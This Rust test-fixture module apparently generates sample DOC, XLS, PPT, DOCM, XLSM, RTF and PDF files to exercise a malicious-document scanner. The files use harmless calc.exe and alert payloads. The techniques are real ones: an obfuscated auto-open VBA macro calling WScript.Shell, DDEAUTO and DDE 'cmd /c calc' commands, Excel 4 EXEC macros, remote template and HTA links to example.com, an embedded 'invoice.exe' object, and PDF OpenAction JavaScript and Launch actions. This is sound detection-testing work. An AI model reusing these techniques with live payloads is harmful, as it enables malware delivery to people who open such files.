use super::compound::{compound, packager_object, web_link};
use super::excel::{
    Cell, built_in_name, call_token, dde_link, macro_workbook, text_token, workbook,
};
use super::package::Package;
use super::pdf::Pdf;
use super::slides::{current_user, stored_object};
use super::vba::{module, project, project_streams};
use super::word::{Document, associated_strings, field};
use super::{fake_program, joined};
use report::Format;

fn macro_text() -> String {
    joined(&[
        "Attribute VB_Name = \"ThisDocument\"\r\nSub Document_Open()\r\n  a = \"WScr\" & \"ipt.\" _\r\n    & Chr(83) & \"hell\"\r\n  Set s = CreateObject(a)\r\n  Sh",
        "ell \"ca",
        "lc.exe\"\r\nEnd Sub\r\n",
    ])
}

fn old_word() -> Vec<u8> {
    let mut document = Document::plain("");
    let command = joined(&["DD", "EAUTO cmd \"/c calc\""]);
    document.body = [&[0x13][..], command.as_bytes(), &[0x14, 0x15]].concat();
    let table = associated_strings("https://example.com/start.dotm");
    let mut streams = project_streams("/Macros", &[module("ThisDocument", macro_text())]);
    streams.push(("/WordDocument".to_owned(), document.stream(&table)));
    streams.push(("/0Table".to_owned(), table));
    streams.push((
        "/ObjectPool/_1/\u{1}Ole10Native".to_owned(),
        packager_object("invoice.exe", &fake_program()),
    ));
    let streams: Vec<_> = streams
        .iter()
        .map(|(path, content)| (path.as_str(), content.as_slice()))
        .collect();
    compound(&streams)
}

fn old_excel() -> Vec<u8> {
    let cell = Cell {
        row: 0,
        column: 0,
        tokens: [
            text_token("calc"),
            text_token(".exe"),
            vec![0x08],
            call_token(0x6e, 1),
        ]
        .concat(),
    };
    let mut stream = macro_workbook(Some(built_in_name(1)), &[cell]);
    stream.extend(workbook(&[dde_link("cmd", "/c calc")]));
    compound(&[("/Workbook", &stream)])
}

fn old_powerpoint() -> Vec<u8> {
    let project = project(&[module("Module1", macro_text())]);
    compound(&[
        ("/PowerPoint Document", &stored_object(&project)),
        ("/Current User", &current_user(false)),
    ])
}

fn modern_word() -> Vec<u8> {
    let link = compound(&[("/\u{1}Ole", &web_link("https://example.com/next.hta"))]);
    Package::macro_word(&field(&[" DD", "EAUTO cmd ", "\"/c calc\""]))
        .external(
            "word/_rels/settings.xml.rels",
            "attachedTemplate",
            "https://example.com/start.dotm",
        )
        .file(
            "word/vbaProject.bin",
            project(&[module("ThisDocument", macro_text())]),
        )
        .file("word/embeddings/oleObject1.bin", link)
        .build()
}

fn modern_excel() -> Vec<u8> {
    Package::excel(
        "<definedNames><definedName name=\"_xlnm.Auto_Open\">M!A1</definedName></definedNames>",
    )
    .file(
        "xl/macrosheets/sheet1.xml",
        "<macrosheet><c r=\"A1\"><f>EXEC(\"calc\"&amp;CHAR(46)&amp;\"exe\")</f></c></macrosheet>",
    )
    .file(
        "xl/externalLinks/externalLink1.xml",
        "<externalLink><ddeLink ddeService=\"cmd\" ddeTopic=\"/c calc\"/></externalLink>",
    )
    .build()
}

fn rich_text() -> Vec<u8> {
    let digits: String = packager_object("invoice.exe", &fake_program())
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect();
    format!("{{\\rtf1{{\\object{{\\*\\objdata {digits}}}}}}}").into_bytes()
}

fn busy_pdf() -> Vec<u8> {
    let script = joined(&["app.al", "ert('opened');"]);
    let form = format!(
        "<xdp><event activity=\"docReady\"><script contentType=\"application/x-javascript\">{script}</script></event></xdp>"
    );
    let action = format!("<</S/J#61vaScript/JS({script})/Next 6 0 R>>");
    Pdf::with_catalog("/OpenAction 5 0 R/AcroForm<</XFA 7 0 R>>/Names<</JavaScript<</Names[(a) 5 0 R]>>/EmbeddedFiles<</Names[(b) 8 0 R]>>>>")
        .page("/AA<</O 5 0 R>>/Annots[<</A<</S/URI/URI(https://example.com/)>>>>]")
        .object_stream(4, &[(5, &action), (6, "<</S/Launch/F(calc.exe)>>")])
        .packed_stream(7, "", form.as_bytes())
        .object(8, "<</Type/Filespec/F(invoice.docm)/EF<</F 9 0 R>>>>")
        .packed_stream(9, "/Type/EmbeddedFile", &modern_word())
        .stream(
            10,
            "/Filter/FlateDecode/DecodeParms<</Predictor 12/Columns 4>>/Type/EmbeddedFile",
            &super::pdf::deflated(&[2; 50]),
        )
        .build()
}

pub fn samples() -> Vec<(&'static str, Format, Vec<u8>)> {
    vec![
        ("doc", Format::Ole, old_word()),
        ("xls", Format::Ole, old_excel()),
        ("ppt", Format::Ole, old_powerpoint()),
        ("docm", Format::Ooxml, modern_word()),
        ("xlsm", Format::Ooxml, modern_excel()),
        ("rtf", Format::Rtf, rich_text()),
        ("pdf", Format::Pdf, busy_pdf()),
    ]
}
